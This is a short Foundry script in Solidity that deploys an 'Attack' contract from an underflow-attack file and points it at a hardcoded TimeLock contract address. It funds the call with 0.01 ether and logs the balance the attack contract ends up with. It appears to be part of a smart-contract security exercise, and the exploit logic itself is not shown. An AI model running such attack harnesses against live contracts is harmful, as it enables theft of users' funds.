//SPDX-License-Identifier: MIT
pragma solidity ^0.6.10;

import {Script, console} from "forge-std/Script.sol";
import {Attack} from "../src/UnderflowAttack.sol";

contract DeployUnderFlowAttack is Script {
    Attack public attack;
    address timeLock = 0x0aFb6D2ebd8A7109Cf8F2B25946b003CC7CE3D71;

    function run() external {
        vm.startBroadcast();
        attack = new Attack(timeLock);
        attack.attack{value: 0.01 ether}();
        vm.stopBroadcast();
        console.log("attack contract balance:", address(attack).balance);
    }
}
